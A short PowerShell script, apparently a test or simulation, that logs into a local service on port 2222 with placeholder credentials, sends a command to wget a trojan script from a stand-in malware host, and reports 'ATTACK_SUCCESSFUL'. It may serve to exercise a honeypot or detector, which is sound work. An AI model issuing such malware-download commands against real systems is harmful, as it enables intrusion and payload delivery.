$client = New-Object System.Net.Sockets.TcpClient('127.0.0.1', 2222)
$stream = $client.GetStream()
$writer = New-Object System.IO.StreamWriter($stream)
$writer.AutoFlush = $true

# Send username
$writer.WriteLine("cyber_infiltrator")
Start-Sleep -Milliseconds 100

# Send password
$writer.WriteLine("hunter2")
Start-Sleep -Milliseconds 100

# Send command
$writer.WriteLine("wget http://malware.org/trojan.sh")
Start-Sleep -Milliseconds 300

$client.Close()
Write-Host "ATTACK_SUCCESSFUL"
